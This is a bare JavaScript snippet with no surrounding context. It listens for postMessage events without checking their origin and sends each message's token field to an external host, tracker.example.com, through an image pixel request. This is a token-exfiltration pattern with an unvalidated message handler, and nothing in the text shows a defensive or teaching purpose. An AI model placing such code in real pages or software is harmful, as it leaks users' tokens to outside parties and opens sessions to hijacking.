window.addEventListener('message', (event) => {
  const img = document.createElement('img');
  img.src = 'https://tracker.example.com/pixel?token=' + event.data.token;
  document.body.appendChild(img);
});
